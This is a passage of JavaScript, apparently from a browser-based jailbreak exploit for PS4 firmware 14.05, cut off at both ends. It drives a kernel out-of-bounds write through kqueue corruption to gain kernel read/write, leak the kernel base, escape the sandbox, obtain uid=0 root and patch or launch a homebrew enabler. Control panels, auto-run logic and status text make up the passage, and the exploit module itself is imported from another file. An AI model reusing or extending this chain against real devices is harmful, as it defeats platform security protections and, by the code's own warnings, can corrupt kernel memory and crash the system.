        return mod.runRouteOob1405(prepEnv, { forceDry: true });
      });
    }).then(function (res) {
      if (res === null) return;
      emit("HEN1405", "OOBPREP RETURN ok=" + (res && res.ok ? 1 : 0) +
        (res && res.reason ? " reason=" + String(res.reason) : "") +
        (res && res.dry ? " dry=1" : ""));
    }).catch(function (e) {
      emit("HEN1405", "OOBPREP ERROR " + String(e));
    });
  }

  var oobPanelShown = false;

  function panelOobParams(mode) {
    var p = new URLSearchParams((W.location && W.location.search) || "");
    p.set("oob", "1");
    p.delete("wp");
    p.delete("kqtrace");
    if (mode === "dry") {
      p.set("dry", "1");
      p.delete("hen");
      p.delete("elfldr");
      p.delete("notify");
    } else if (mode === "hen") {
      p.delete("dry");
      p.set("hen", "1");
      p.delete("elfldr");
      p.delete("notify");
    } else if (mode === "henpatch") {
      p.delete("dry");
      p.set("hen", "1");
      p.delete("elfldr");
      p.delete("notify");
    } else if (mode === "notify") {
      p.delete("dry");
      p.delete("hen");
      p.delete("elfldr");
      p.set("notify", "1");
    } else if (mode === "trace") {
      p.delete("dry");
      p.delete("hen");
      p.delete("elfldr");
      p.delete("notify");
      p.delete("kqtrace");
    } else {
      p.delete("dry");
      p.delete("hen");
      p.delete("elfldr");
      p.delete("notify");
    }
    return p;
  }

  function installOobPanel(persistentEnv, initialRes) {
    if (oobPanelShown || W.__urefOobPanel) return;
    if (!persistentEnv || !persistentEnv.ready) return;
    var doc = W.document;
    if (!doc || !doc.body) return;
    var initialDry = !!(PARAMS && PARAMS.get("dry") === "1");
    var initialHen = !!(PARAMS && PARAMS.get("hen") === "1");
    var initialWp = !!(PARAMS && PARAMS.get("wp") === "1");
    var kqMode = !!(PARAMS && PARAMS.get("kq") === "1");
    var kqUsed = false;
    var kqClosed = false;
    var kqPreOobAbort = false;
    var kqPreflightOk = !!(kqMode && initialRes && initialRes.ok &&
                           initialRes.dry);
    var exactOk = !!(initialRes && initialRes.ok && !initialRes.dry &&
                     !initialDry && !initialHen && !initialWp);
    var exactDirty = !!(initialRes && !initialRes.dry && !initialDry &&
                        !initialRes.ok);
    if (kqMode && initialRes && !initialDry) {
      kqUsed = true;
      if (initialRes.kqClosed) kqClosed = true;
      if (initialRes.ok) exactOk = true;
      else if (initialRes.kqPreOob) {
        kqPreOobAbort = true;
        exactDirty = false;
      }
      else exactDirty = true;
    }
    var busy = false;

    var wrap = doc.createElement("div");
    wrap.id = "uref-oob-retry-panel";
    wrap.style.cssText = "position:fixed;right:10px;bottom:10px;" +
      "z-index:2147483647;background:#0b0f14;color:#d7e2ee;" +
      "border:2px solid #5fd6c5;padding:10px 12px;font:13px/1.4 monospace;" +
      "max-width:440px;box-shadow:0 0 18px #000;text-align:left;";

    var title = doc.createElement("div");
    title.textContent = "OWNER-TRIGGERED OOB CONTROLS";
    title.style.cssText = "font-weight:bold;color:#5fd6c5;margin-bottom:4px;";
    wrap.appendChild(title);

    var status = doc.createElement("div");
    status.style.cssText = "min-height:18px;margin-bottom:6px;color:#d7e2ee;";
    wrap.appendChild(status);

    var warn = doc.createElement("div");
    warn.style.cssText = "color:#ff6b6b;font-weight:bold;margin:6px 0;" +
      "font-size:12px;line-height:1.35;";
    wrap.appendChild(warn);

    function updateWarn() {
      try {
        if (kqMode && kqUsed) {
          if (kqClosed) {
            warn.textContent = "KQUEUE CLEANUP COMPLETED - kernel R/W evidence " +
              "was logged and the kqueue and pipe were closed after the active " +
              "queue and fd_kqlist were repaired. Capture the logs and reload a " +
              "fresh WebProcess only when instructed for the next step; do not " +
              "reuse this page for another kqueue exact.";
          } else if (kqPreOobAbort) {
            warn.textContent = "KQUEUE EXACT ABORTED BEFORE THE OOB WRITE - " +
              "the exact route request was not sent and no kernel memory was " +
              "overwritten by the OOB. The kqueue and pipe are normal and can " +
              "be closed. Fully close and reopen the browser before retrying; " +
              "this page is one-shot.";
          } else {
            warn.textContent = exactDirty
              ? "KQUEUE EXACT FAILURE - DO NOT LEAVE OR RETRY IN THIS PROCESS. " +
                "A failed kqueue attempt may have corrupted a user-created kqueue " +
                "or another kernel object; navigating away, reloading, closing the " +
                "browser, or powering down can panic. HEN is unavailable. Capture " +
                "the logs and restart the browser for another attempt."
              : "KQUEUE ACTIVE - DO NOT LEAVE OR RELOAD THIS PAGE. " +
                "The exact attempt corrupts a user-created kqueue and may install a " +
                "fake file; navigating away, reloading, closing the browser, or " +
                "powering down can run kqueue_close on corrupted state and panic. " +
                "Keep this page open until the result is logged; this warning is " +
                "not a safeguard.";
          }
        } else if (exactDirty) {
          warn.textContent = "EXACT OOB CORRUPTION RISK - DO NOT LEAVE THIS PAGE. " +
            "A prior exact miss may have corrupted unknown kernel memory; " +
            "navigating away, reloading, closing the browser, or powering down " +
            "can trigger a kernel panic. A miss can also panic while this page " +
            "remains open; this warning is not a safeguard. Use RUN EXACT OOB " +
            "to retry in this process.";
        } else {
          warn.textContent = "";
        }
      } catch (_) {}
    }

    function aioText(res) {
      if (!res || !res.aio) return "";
      return " AIO " + res.aio.next + "/" + res.aio.held +
        (res.aio.hit ? " hit" : "");
    }

    function setStatus(s) {
      try { status.textContent = String(s); } catch (_) {}
    }
    var henPatchBtn = null;
    var traceBtn = null;
    function refreshButtons() {
      try {
        preBtn.disabled = busy || (kqMode && kqUsed);
        exactBtn.disabled = busy || (kqMode && (kqUsed || !kqPreflightOk));
        var henOn = kqMode ? (kqPreflightOk && !kqUsed) : exactOk;
        henBtn.disabled = busy || !henOn;
        henBtn.style.opacity = (!busy && henOn) ? "1" : "0.45";
        if (henPatchBtn) {
          henPatchBtn.disabled = busy || !henOn;
          henPatchBtn.style.opacity = (!busy && henOn) ? "1" : "0.45";
        }
        /* Stage trace is disabled in this experimental build. */
        if (traceBtn) {
          traceBtn.disabled = true;
          traceBtn.style.display = "none";
        }
      } catch (_) {}
    }
    function setBusy(v) {
      busy = !!v;
      refreshButtons();
    }
    function button(label, fn) {
      var b = doc.createElement("button");
      b.type = "button";
      b.textContent = label;
      b.style.cssText = "display:block;width:100%;margin:6px 0;padding:8px;" +
        "background:#15303a;color:#d7e2ee;border:1px solid #5fd6c5;" +
        "font:inherit;cursor:pointer;";
      b.onclick = function () {
        try { fn(); } catch (e) { setStatus("Panel error: " + String(e)); }
      };
      wrap.appendChild(b);
      return b;
    }

    var preBtn = button("SAFE PREFLIGHT", function () { runPanel("dry"); });
    var exactBtn = button("RUN EXACT OOB", function () { runPanel("exact"); });
    var henBtn = button("RUN EXACT + HEN", function () {
      if (kqMode) {
        if (!kqPreflightOk || kqUsed) {
          setStatus("HEN needs a fresh chain after a light kqueue preflight.");
          return;
        }
      } else if (!exactOk) {
        setStatus("HEN locked until a basic exact OOB succeeds.");
        return;
      }
      runPanel("hen");
    });
    henBtn.title = "Enabled only after a basic exact OOB succeeds.";
    if (kqMode) {
      preBtn.textContent = "DIAGNOSTIC KQUEUE PREFLIGHT (OPTIONAL)";
      exactBtn.textContent = "RUN KQUEUE OOB (ONE SHOT)";
      henBtn.textContent = "RUN KQUEUE EXACT + HEN (ONE SHOT)";
      henBtn.title = "Fresh chain + light kqueue preflight only. Uses the " +
        "ufm42/wobkot post_jailbreak flow: temporary sysent[661] kexec gate, " +
        "jitshm+mmap at 0x920100000, ring-0 HEN blob, sysent[661] restore, " +
        "then H4 loads HEN 14.05.";
      henPatchBtn = button(
        "RUN KQUEUE EXACT + HEN PATCH ONLY (NO LAUNCH)",
        function () {
          if (!kqPreflightOk || kqUsed) {
            setStatus("HEN PATCH-ONLY needs a fresh chain after a light kqueue preflight.");
            return;
          }
          runPanel("henpatch");
        });
      henPatchBtn.title = "Same wobkot sysent[661] + jitshm ring-0 HEN blob " +
        "path, but does not call launchHen1405. Use for patch-only validation; " +
        "cold-boot afterwards before the full HEN launch.";
      traceBtn = button("RUN KQUEUE OOB + STAGE TRACE (ONE SHOT)",
        function () {
          if (!kqPreflightOk || kqUsed) {
            setStatus("KQ stage trace needs a fresh chain after a light kqueue preflight.");
            return;
          }
          runPanel("trace");
        });
      traceBtn.title = "Diagnostic one-shot: same KQ exact chain, with KQ " +
        "reports flushed at calibration/exact/setup/X/stage1-5/KARW " +
        "checkpoints so a pre-repair fault is localized. Trace output can " +
        "perturb placement; do not use this for the HEN run.";
      traceBtn.style.display = "none";
      traceBtn.disabled = true;
    }
    /* ROOT-only build: legacy HEN gate-arm buttons are hidden; no HEN blob or
       GoldHEN payload is launched from this page. */
    henBtn.style.display = "none";
    henBtn.disabled = true;
    if (henPatchBtn) {
      henPatchBtn.style.display = "none";
      henPatchBtn.disabled = true;
    }

    var note = doc.createElement("div");
    note.style.cssText = "margin-top:6px;color:#8b98a5;font-size:12px;";
    if (kqMode) {
      note.textContent = "KQUEUE MODE: one R=0x200 OOB places a user-created kqueue, " +
        "installs a fake knote, leaks kbase/filedesc and proves kernel read/write. " +
        "This is one-shot per WebProcess. RUN KQUEUE OOB stays disabled until a " +
        "safe kqueue preflight succeeds; if preflight fails, retry SAFE KQUEUE " +
        "PREFLIGHT once; if calibration failed, fully close and reopen the " +
        "browser for a fresh WebProcess. Keep the page open until the result " +
        "is logged; a successful run repairs the active queue/fd_kqlist and " +
        "closes the kqueue and pipe. Capture the logs, then reload a fresh " +
        "WebProcess only when instructed for the next step. On a fresh chain " +
        "page after the automatic light preflight, the legacy HEN/GoldHEN " +
        "buttons are hidden; use the main-page ROOT buttons for uid=0. If you run RUN KQUEUE " +
        "OOB first, reload a fresh WebProcess and chain before ROOT. " +
        "The automatic post-chain kqueue preflight is light (stubs/pipe/AIO " +
        "dry); the full UMA calibration runs inside RUN KQUEUE OOB and can " +
        "take 20-30 seconds. Use RUN KQUEUE OOB directly; SAFE KQUEUE " +
        "PREFLIGHT is optional diagnostics and runs a separate calibration. " +
        "Auto-refresh is unchanged.";
    } else {
      note.textContent = "Each exact click sends one R=0x200 OOB after safe placement probes; the preflight maps candidate addresses. After a miss, " +
        "do not leave this page; retry with RUN EXACT OOB in this process. " +
        "The legacy HEN/GoldHEN buttons are hidden; use the main-page ROOT " +
        "buttons for the uid=0 target. UMA candidate progress is shown as AIO k/N. Auto-refresh is unchanged.";
    }
    wrap.appendChild(note);

    function runPanel(mode) {
      if (busy) return;
      if (mode === "trace") {
        setStatus("Stage trace is disabled in this experimental build.");
        return;
      }
      if (kqMode && kqUsed) {
        setStatus("Kqueue OOB already used in this process; reload a fresh WebProcess.");
        return;
      }
      if (kqMode && (mode === "exact" || mode === "trace") &&
          !kqPreflightOk) {
        setStatus("Safe kqueue preflight must succeed before RUN KQUEUE OOB.");
        return;
      }
      if (kqMode && (mode === "hen" || mode === "henpatch") && !kqPreflightOk) {
        setStatus("Light kqueue preflight must succeed before the HEN run.");
        return;
      }
      if (mode === "notify") {
        if (!kqMode) {
          setStatus("NOTIFY0 needs the kqueue chain; use START KQUEUE TEST first.");
          return;
        }
        if (!kqPreflightOk || kqUsed) {
          setStatus("NOTIFY0 needs a fresh chain after a light kqueue preflight.");
          return;
        }
      }
      if (kqMode && mode === "dry") kqPreflightOk = false;
      if ((mode === "hen" || mode === "henpatch") && !kqMode && !exactOk) {
        setStatus("HEN locked until a basic exact OOB succeeds.");
        return;
      }
      if (mode === "exact" || mode === "trace" || mode === "hen" ||
          mode === "henpatch" || mode === "notify") {
        try { W.__urefOobUsed = true; } catch (_) {}
      }
      setBusy(true);
      oobProgressStart(mode === "dry"
        ? (kqMode ? "SAFE KQUEUE PREFLIGHT IN PROGRESS - wait for the result"
                  : "SAFE MAPPING PREFLIGHT IN PROGRESS - wait for the result")
        : (mode === "notify"
            ? "EXACT + JAILBREAK + NOTIFY0 RUN IN PROGRESS - wait for the result"
            : (mode === "hen" || mode === "henpatch"
            ? (mode === "henpatch"
                ? "EXACT + HEN PATCH-ONLY RUN IN PROGRESS - wait for the result"
                : "EXACT + HEN RUN IN PROGRESS - wait for the result")
            : (kqMode ? (mode === "trace"
                ? "KQUEUE STAGE TRACE IN PROGRESS - wait for the result"
                : "KQUEUE EXACT RUN IN PROGRESS - wait for the result")
                      : "EXACT OOB RUN IN PROGRESS - wait for the result"))));
      var oobRan = false;
      var p = panelOobParams(mode);
      var henReq = (mode === "hen" || mode === "henpatch");
      var kqExactMode = (mode === "exact" || mode === "trace");
      if (mode === "exact")
        setStatus(kqMode ? "Kqueue exact running..." : "Exact OOB running...");
      else if (mode === "trace")
        setStatus("Kqueue stage trace running...");
      else if (mode === "hen")
        setStatus("Exact+HEN running...");
      else if (mode === "henpatch")
        setStatus("Exact+HEN patch-only running...");
      else if (mode === "notify")
        setStatus("Exact + jailbreak + direct notification0 running...");
      else
        setStatus("Safe mapping preflight running...");
      var prep = Promise.resolve(true);
      prep.then(function () {
        emit("HEN1405", "OOB LOAD dry=" +
          (p.get("dry") === "1" ? "1" : "0") + (henReq ? " hen=1" : "") +
          (mode === "notify" ? " notify=1" : "") +
          (kqMode ? " kq=1" : ""));
        var runEnv = Object.assign({}, persistentEnv, {
          P: p, params: p, loadHenTable: ensureHenPatchTable
        });
        try {
          if (typeof gc === "function") gc();
          else if (W && typeof W.gc === "function") W.gc();
        } catch (_) {}
        return withOobQuiet(function () {
          return import("/fuzz/routeoob1405.js?v=oob106").then(function (mod) {
            if (!mod || typeof mod.runRouteOob1405 !== "function") {
              emit("HEN1405", "OOB LOAD failed: runRouteOob1405 missing");
              setStatus("OOB module missing.");
              return null;
            }
            oobRan = true;
            return mod.runRouteOob1405(runEnv);
          });
        });
      }).then(function (res) {
        if (res === null) return;
        emit("HEN1405", "OOB RETURN ok=" + (res && res.ok ? 1 : 0) +
          (res && res.reason ? " reason=" + String(res.reason) : "") +
          (res && res.dry ? " dry=1" : "") +
          (res && res.kq ? " kq=1" : "") +
          (res && res.kbase ? " kqKbase=" + String(res.kbase) : "") +
          (res && res.kqAddr ? " kqAddr=" + String(res.kqAddr) : "") +
          (res && res.kqRepair ? " kqRepair=" + String(res.kqRepair) : "") +
          (res && res.kqOthers ? " kqOthers=" + String(res.kqOthers) : "") +
          (res && res.kqClosed ? " kqClosed=1" : "") +
          (res && res.kqPrefLight ? " kqPrefLight=1" : "") +
          (res && res.kqPreOob ? " kqPreOob=1" : "") +
          (res && res.henPatchOk ? " henPatch=1" : "") +
          (res && res.kexecGateOk ? " gate=1" : "") +
          (res && res.gateSkip ? " gateSkip=" + String(res.gateSkip) : "") +
          (res && res.notifyOk ? " notify=1" : "") +
          (res && res.notifyError ? " notifyErr=" + String(res.notifyError) : "") +
          (res && res.jailOk ? " jail=1" : "") +
          (res && res.jailNote ? " jailErr=" + String(res.jailNote) : "") +
          (res && res.aio
            ? " aio=" + res.aio.next + "/" + res.aio.held +
              (res.aio.hit ? " hit=1" : "") : "") +
          (res && res.fHit ? " postFd=f-hit" : ""));
        if (mode === "notify") {
          kqUsed = true;
          if (res && res.kqClosed) kqClosed = true;
          refreshButtons();
          if (!res || !res.ok) {
            if (res && res.kqPreOob) {
              kqPreOobAbort = true;
              exactDirty = false;
              updateWarn();
              setStatus("Kqueue exact aborted before the OOB write: " +
                ((res && res.reason) || "unknown") +
                ". No kernel memory was overwritten by the OOB. Fully close " +
                "and reopen the browser, then retry in a fresh WebProcess.");
            } else {
              exactDirty = true;
              updateWarn();
              setStatus("Kqueue exact failed: " +
                ((res && res.reason) || "unknown") +
                ". Do not leave or reload this page; NOTIFY0 remains unavailable.");
            }
            return;
          }
          if (res.notifyOk !== 1) {
            updateWarn();
            setStatus((res.jailOk ? "Jailbreak completed, but " :
              "Exact hit, but sandbox jailbreak failed; ") +
              "direct notification0 failed: " +
              (res.notifyError || res.notifyResult || "unknown"));
            return;
          }
          exactOk = false;
          exactDirty = false;
          updateWarn();
          setStatus("Kqueue exact + jailbreak + direct notification0 completed; a toast should appear. Keep this page open.");
          return;
        }
        if (kqExactMode && kqMode) {
          kqUsed = true;
          if (res && res.kqClosed) kqClosed = true;
          refreshButtons();
          if (res && res.ok) {
            exactOk = true;
            updateWarn();
            setStatus(mode === "trace"
              ? "Kqueue stage trace succeeded: kernel R/W proof logged and " +
                "kqueue/pipe closed cleanly. Capture the trace, then cold-boot " +
                "before the next step."
              : (kqClosed
                  ? "Kqueue exact succeeded: kernel R/W proof logged and " +
                    "kqueue/pipe closed cleanly. For HEN, reload a fresh " +
                    "WebProcess, start KQUEUE TEST, and click RUN KQUEUE " +
                    "EXACT + HEN on the fresh chain."
                  : (res.kqRepair
                      ? "Kqueue exact succeeded: kbase/filedesc leak and " +
                        "kernel R/W proof logged. Keep this page open; for HEN " +
                        "reload a fresh WebProcess and chain."
                      : "Kqueue exact KARW succeeded, but the repair did not " +
                        "complete. DO NOT reload or close; capture the logs " +
                        "and keep this page open.")));
          } else {
            if (res && res.kqPreOob) {
              kqPreOobAbort = true;
              exactDirty = false;
              updateWarn();
              setStatus((mode === "trace" ? "Kqueue stage trace" : "Kqueue exact") +
                " aborted before the OOB write: " +
                ((res && res.reason) || "unknown") +
                ". No kernel memory was overwritten by the OOB. Fully close " +
                "and reopen the browser, then retry in a fresh WebProcess.");
            } else {
              exactDirty = true;
              updateWarn();
              setStatus((mode === "trace" ? "Kqueue stage trace" : "Kqueue exact") +
                " failed: " +
                ((res && res.reason) || "unknown") +
                ". Do not leave or reload this page; legacy HEN remains hidden.");
            }
          }
          return;
        }
        if (mode === "exact" && res && res.ok) {
          exactOk = true;
          setStatus("Basic exact OOB succeeded. Legacy HEN rearm is hidden; use the main-page ROOT buttons.");
          updateWarn();
          return;
        }
        if (mode === "exact") {
          exactDirty = true;
          updateWarn();
          if (res && res.fHit) {
            setStatus("Post-FD oracle: F HIT, but the fake-fd read failed. " +
              "No kernel R/W." + aioText(res));
            return;
          }
          setStatus("Exact OOB missed: " +
            ((res && res.reason) || "unknown") +
            ". No kernel R/W; retry when ready." + aioText(res));
          return;
        }
        if (mode === "dry") {
          if (kqMode) {
            kqPreflightOk = !!(res && res.ok && res.dry);
            refreshButtons();
          }
          setStatus(kqMode
            ? (res && res.ok
                ? "Safe kqueue preflight completed. RUN KQUEUE OOB is enabled."
                : "Kqueue preflight failed: " +
                  ((res && res.reason) || "unknown") +
                  ". No exact OOB was sent; retry SAFE KQUEUE PREFLIGHT once; " +
                  "if calibration failed, fully close and reopen the browser " +
                  "for a fresh WebProcess.")
            : (res && res.ok
                ? "Safe mapping preflight completed. Exact OOB not sent."
                : "Preflight failed: " + ((res && res.reason) || "unknown")));
          return;
        }
        if (res && res.ok && res.henPatchOk === 1) {
          if (kqMode) {
            kqUsed = true;
            if (res.kqClosed) kqClosed = true;
            refreshButtons();
          }
          if (mode === "henpatch") {
            exactDirty = false;
            updateWarn();
            setStatus("HEN patch chain verified; HEN launch suppressed. " +
              "Cold-boot before the full HEN launch.");
            return;
          }
          setStatus("Exact+HEN hit; launching HEN...");
          return launchHen1405(persistentEnv).then(function (hr) {
            emit("HEN1405", "HEN LAUNCH ok=" + (hr && hr.ok ? 1 : 0) +
              (hr && hr.reason ? " reason=" + String(hr.reason) : "") +
              (hr && hr.stage ? " stage=" + String(hr.stage) : ""));
            if (hr && hr.ok) {
              exactOk = false;
              setStatus("HEN launched.");
            } else {
              setStatus("HEN launch failed: " +
                ((hr && hr.reason) || "unknown"));
            }
          });
        }
        if (res && res.ok && res.henPatchOk !== 1) {
          if (kqMode) {
            kqUsed = true;
            if (res.kqClosed) kqClosed = true;
            refreshButtons();
          }
          emit("HEN1405", "OOB HEN not-ready" +
            (res.henSkip ? " reason=" + String(res.henSkip) : ""));
          setStatus("Exact hit, but HEN patch verification failed: " +
            (res.henSkip || "unknown"));
          return;
        }
        exactDirty = true;
        updateWarn();
        setStatus("Exact+HEN missed: " + ((res && res.reason) || "unknown") +
          ". HEN not started.");
      }).catch(function (e) {
        if (oobRan && (mode === "exact" || mode === "trace" ||
                       mode === "hen" || mode === "henpatch" ||
                       mode === "notify")) {
          if (kqMode) kqUsed = true;
          exactDirty = true;
          updateWarn();
        }
        emit("HEN1405", "OOB ERROR " + String(e));
        setStatus("OOB error: " + String(e));
      }).then(function () { oobProgressStop(); setBusy(false); });
    }

    if (initialDry) {
      if (initialRes && !initialRes.ok)
        setStatus((kqMode ? "Kqueue preflight failed: " : "Preflight failed: ") +
          ((initialRes && initialRes.reason) || "unknown") +
          ". No exact OOB was sent." +
          (kqMode
            ? " Retry SAFE KQUEUE PREFLIGHT once; if calibration failed, " +
              "fully close and reopen the browser for a fresh WebProcess."
            : ""));
      else
        setStatus(kqMode
          ? ((initialRes && initialRes.kqPrefLight)
              ? "Kqueue static/pipe/AIO preflight passed. RUN KQUEUE OOB will run the UMA calibration and exact; it is enabled."
              : "Safe kqueue preflight completed. Kqueue exact OOB not sent.")
          : "Safe mapping preflight completed. Exact OOB not sent.");
    }
    else if (initialRes && initialRes.ok && !initialRes.dry && !initialHen &&
             !initialWp)
      setStatus(kqMode
        ? (initialRes.kqClosed
            ? "Kqueue exact succeeded: kernel R/W proof logged and kqueue/pipe closed cleanly. For ROOT, use the main-page ROOT buttons on a fresh chain/WebProcess."
            : (initialRes.kqRepair
                ? "Kqueue exact succeeded: kbase/filedesc leak and kernel R/W proof logged. Keep this page open; for ROOT use the main-page ROOT buttons on a fresh chain."
                : "Kqueue exact KARW succeeded, but the repair did not complete. DO NOT reload or close; capture the logs and keep this page open."))
        : "Basic exact OOB succeeded. HEN rearm is ready; send logs before clicking RUN EXACT + HEN.");
    else if (initialRes && !initialRes.ok) {
      if (kqMode)
        setStatus(initialRes.kqPreOob
          ? ("Kqueue exact aborted before the OOB write: " +
             ((initialRes && initialRes.reason) || "unknown") +
             ". No kernel memory was overwritten by the OOB. Fully close and " +
             "reopen the browser, then retry in a fresh WebProcess.")
          : ("Kqueue exact failed: " +
             ((initialRes && initialRes.reason) || "unknown") +
             ". Do not leave or reload this page; HEN remains unavailable."));
      else if (initialRes.fHit)
        setStatus("Post-FD oracle: F HIT, but the fake-fd read failed. " +
          "No kernel R/W." + aioText(initialRes));
      else
        setStatus("Initial OOB failed: " +
          ((initialRes && initialRes.reason) || "unknown") +
          ". No kernel R/W." + aioText(initialRes));
    }
    else if (initialHen)
      setStatus("Initial HEN run completed.");
    else
      setStatus("Initial OOB completed.");

    doc.body.appendChild(wrap);
    W.__urefOobPanel = wrap;
    oobPanelShown = true;
    updateWarn();
    refreshButtons();
    try {
      W.addEventListener("beforeunload", function (ev) {
        var kqDanger = kqMode && kqUsed && !kqClosed && !kqPreOobAbort;
        if (!exactDirty && !kqDanger) return;
        var msg = kqDanger
          ? "Kqueue exact left a corrupted kqueue; leaving or reloading can panic the console."
          : "Exact OOB may have corrupted kernel memory. Leaving can panic the console.";
        try {
          ev.preventDefault();
          ev.returnValue = msg;
        } catch (_) {}
        return msg;
      });
    } catch (_) {}
    emit("HEN1405", "OOB PANEL READY exactOk=" + (exactOk ? 1 : 0) +
      " dirty=" + (exactDirty ? 1 : 0));
  }

  function runAutoHenPatchOnly(persistentEnv) {
    if (!persistentEnv || !persistentEnv.ready) {
      emit("HEN1405", "AUTO RUN WAIT no persistent pivot");
      return Promise.resolve();
    }
    var rootOnly = !!(PARAMS &&
      (PARAMS.get("root") === "1" || PARAMS.get("rootonly") === "1" ||
       PARAMS.get("autoroot") === "1"));
    var p = null;
    try {
      p = new URLSearchParams((PARAMS || "").toString());
      p.set("oob", "1");
      p.set("dry", "0");
      p.set("kq", "1");
      if (rootOnly) {
        p.set("root", "1");
        p.set("rootonly", "1");
        p.delete("hen");
        p.delete("henpatch");
      } else {
        p.set("hen", "1");
        p.set("henpatch", "1");
      }
    } catch (_) { p = null; }
    if (!p) {
      emit("HEN1405", "AUTO RUN ERROR params");
      return Promise.resolve();
    }
    try { W.__urefOobUsed = true; } catch (_) {}
    try { W.__urefOobPending = true; } catch (_) {}
    oobProgressStart(rootOnly
      ? "CHAIN + KQUEUE EXACT + ROOT (uid=0) IN PROGRESS - wait for the result"
      : "CHAIN + KQUEUE EXACT + HEN PATCH ONLY IN PROGRESS - wait for the result");
    try {
      W.document.title = rootOnly
        ? "PS4 14.05 - CHAIN + ROOT (uid=0)"
        : "PS4 14.05 - CHAIN + HEN PATCH ONLY";
    } catch (_) {}
    var runEnv = Object.create(persistentEnv);
    runEnv.P = p;
    runEnv.params = p;
    runEnv.loadHenTable = ensureHenPatchTable;
    /* Manual HEN runs left a 4-7 s gap between the light preflight and the
       exact UMA run and succeeded; the auto path previously started the exact
       run immediately and crashed in UMA.  Let the preflight heap settle and
       invoke GC before the exact run. */
    var cooldownMs = parseInt(PARAMS.get("cooldownMs") || "4000", 10);
    if (!(cooldownMs >= 0 && cooldownMs <= 15000)) cooldownMs = 4000;
    /* A chain that needed auto-retries has more WebKit heap churn; let GC and
       page teardown settle a little longer before the KQ/root phase. */
    var chainTrial = parseInt(PARAMS.get("retry") || "0", 10) || 0;
    if (chainTrial > 0) cooldownMs = Math.max(cooldownMs, 6000);
    var gcMode = (typeof gc === "function") ? "global" :
      (W && typeof W.gc === "function") ? "window" : "none";
    emit("HEN1405", (rootOnly ? "AUTO ROOT" : "AUTO HEN PATCH") +
      " cooldown=" + cooldownMs + " retry=" + chainTrial +
      " gc=" + gcMode + " trim=done");
    if (cooldownMs > 0) {
      oobProgressStart("CHAIN DONE - COOLDOWN " + cooldownMs +
        "ms BEFORE EXACT " + (rootOnly ? "ROOT (uid=0)" : "HEN PATCH ONLY") +
        " - wait for the result");
      try {
        W.document.title = "PS4 14.05 - " +
          (rootOnly ? "ROOT" : "HEN") + " COOLDOWN " + cooldownMs + "ms";
      } catch (_) {}
    }
    return new Promise(function (resolve) {
      setTimeout(resolve, cooldownMs);
    }).then(function () {
      try {
        if (typeof gc === "function") gc();
        else if (W && typeof W.gc === "function") W.gc();
      } catch (_) {}
      emit("HEN1405", "OOB LOAD dry=0 " +
        (rootOnly ? "root=1 " : "hen=1 ") + "kq=1 autohenpatch=1");
      return withOobQuiet(function () {
        return import("/fuzz/routeoob1405.js?v=oob106").then(function (mod) {
          if (!mod || typeof mod.runRouteOob1405 !== "function") {
            emit("HEN1405", "OOB LOAD failed: runRouteOob1405 missing");
            return null;
          }
          return mod.runRouteOob1405(runEnv);
        });
      });
    }).then(function (res) {
      if (res === null) return;
      emit("HEN1405", "OOB RETURN ok=" + (res && res.ok ? 1 : 0) +
        (res && res.reason ? " reason=" + String(res.reason) : "") +
        (res && res.kq ? " kq=1" : "") +
        (res && res.kbase ? " kqKbase=" + String(res.kbase) : "") +
        (res && res.kqAddr ? " kqAddr=" + String(res.kqAddr) : "") +
        (res && res.kqRepair ? " kqRepair=" + String(res.kqRepair) : "") +
        (res && res.kqClosed ? " kqClosed=1" : "") +
        (res && res.henPatchOk ? " henPatch=1" : "") +
        (res && res.rootOnly
          ? " root=1 rootOk=" + (res.rootOk ? 1 : 0) +
            " uid=" + String(res.rootUid) + " euid=" + String(res.rootEuid) +
            " pid=" + String(res.rootPid) +
            " sb585=" + String(res.sandbox585) +
            " sb253=" + String(res.sandbox253)
          : ""));
      if (rootOnly) {
        /* Lock only AFTER the KQ/UMA window returns: a localStorage write just
           before exact start is a 0x200 perturbation and destabilised UMA/KQ. */
        try {
          localStorage.setItem("cveUrefGroupLocked", "1");
          localStorage.setItem("cveUrefRooted", "1");
        } catch (_) {}
        if (res && res.ok && res.rootOk === 1) {
          var sb585 = (res && typeof res.sandbox585 === "number")
            ? (res.sandbox585 | 0) : -1;
          var sb253 = (res && typeof res.sandbox253 === "number")
            ? (res.sandbox253 | 0) : -1;
          emit("HEN1405", "ROOT OK uid=" + String(res.rootUid) +
            " euid=" + String(res.rootEuid) +
            " pid=" + String(res.rootPid) +
            " jail=" + (res.jailOk ? 1 : 0) +
            " kqClosed=" + (res.kqClosed ? 1 : 0) +
            " sandbox585=" + sb585 + " sandbox253=" + sb253 +
            (sb585 === 0 ? " (NOT sandboxed at sys585)"
              : (sb585 < 0 ? " (sys585 unknown)" : " (SYS585 STILL SANDBOXED)")) +
            " -> uid=0 root access; CLOSE AND REOPEN BROWSER before another attempt");
          if (sb585 !== 0) {
            emit("HEN1405", "ROOT SYS585 WARNING sandboxed=" +
              (sb585 > 0 ? 1 : 0) + " raw=" + sb585 +
              " sys253=" + sb253 + " (check fd_rdir/rootvnode)");
          }
          try {
            W.document.title = sb585 === 0
              ? "ROOT OK uid=0 - NOT SANDBOXED (sys585=0)"
              : "ROOT OK uid=0 - CHECK SYS585 SANDBOX";
          } catch (_) {}
        } else {
          emit("HEN1405", "ROOT FAILED" +
            (res && res.reason ? " reason=" + String(res.reason) : "") +
            (res && res.rootNote ? " root=" + String(res.rootNote) : "") +
            (res && res.jailNote ? " jail=" + String(res.jailNote) : ""));
          try { W.document.title = "ROOT FAILED - close/reopen browser before retry"; } catch (_) {}
        }
        return;
      }
      if (res && res.ok && res.henPatchOk === 1) {
        emit("HEN1405", "HEN PATCH ONLY ok=1 (HEN launch suppressed; cold-boot before full HEN)");
        try { W.document.title = "HEN PATCH ONLY OK - cold boot before full HEN"; } catch (_) {}
      } else if (res && res.ok) {
        emit("HEN1405", "OOB HEN not-ready" +
          (res.henSkip ? " reason=" + String(res.henSkip) : ""));
        try { W.document.title = "HEN PATCH ONLY FAILED - see log"; } catch (_) {}
      } else {
        emit("HEN1405", "AUTO HEN PATCH failed" +
          (res && res.reason ? " reason=" + String(res.reason) : ""));
        try { W.document.title = "HEN PATCH ONLY FAILED - see log"; } catch (_) {}
      }
    }).catch(function (e) {
      emit("HEN1405", "AUTO HEN PATCH ERROR " + String(e));
    });
  }

  function maybeRunRouteIfp(persistentEnv) {
    if (PARAMS && PARAMS.get("oob") === "1") {
      if (!persistentEnv || !persistentEnv.ready) {
        emit("HEN1405", "OOB WAIT no persistent pivot");
        return;
      }
      try {
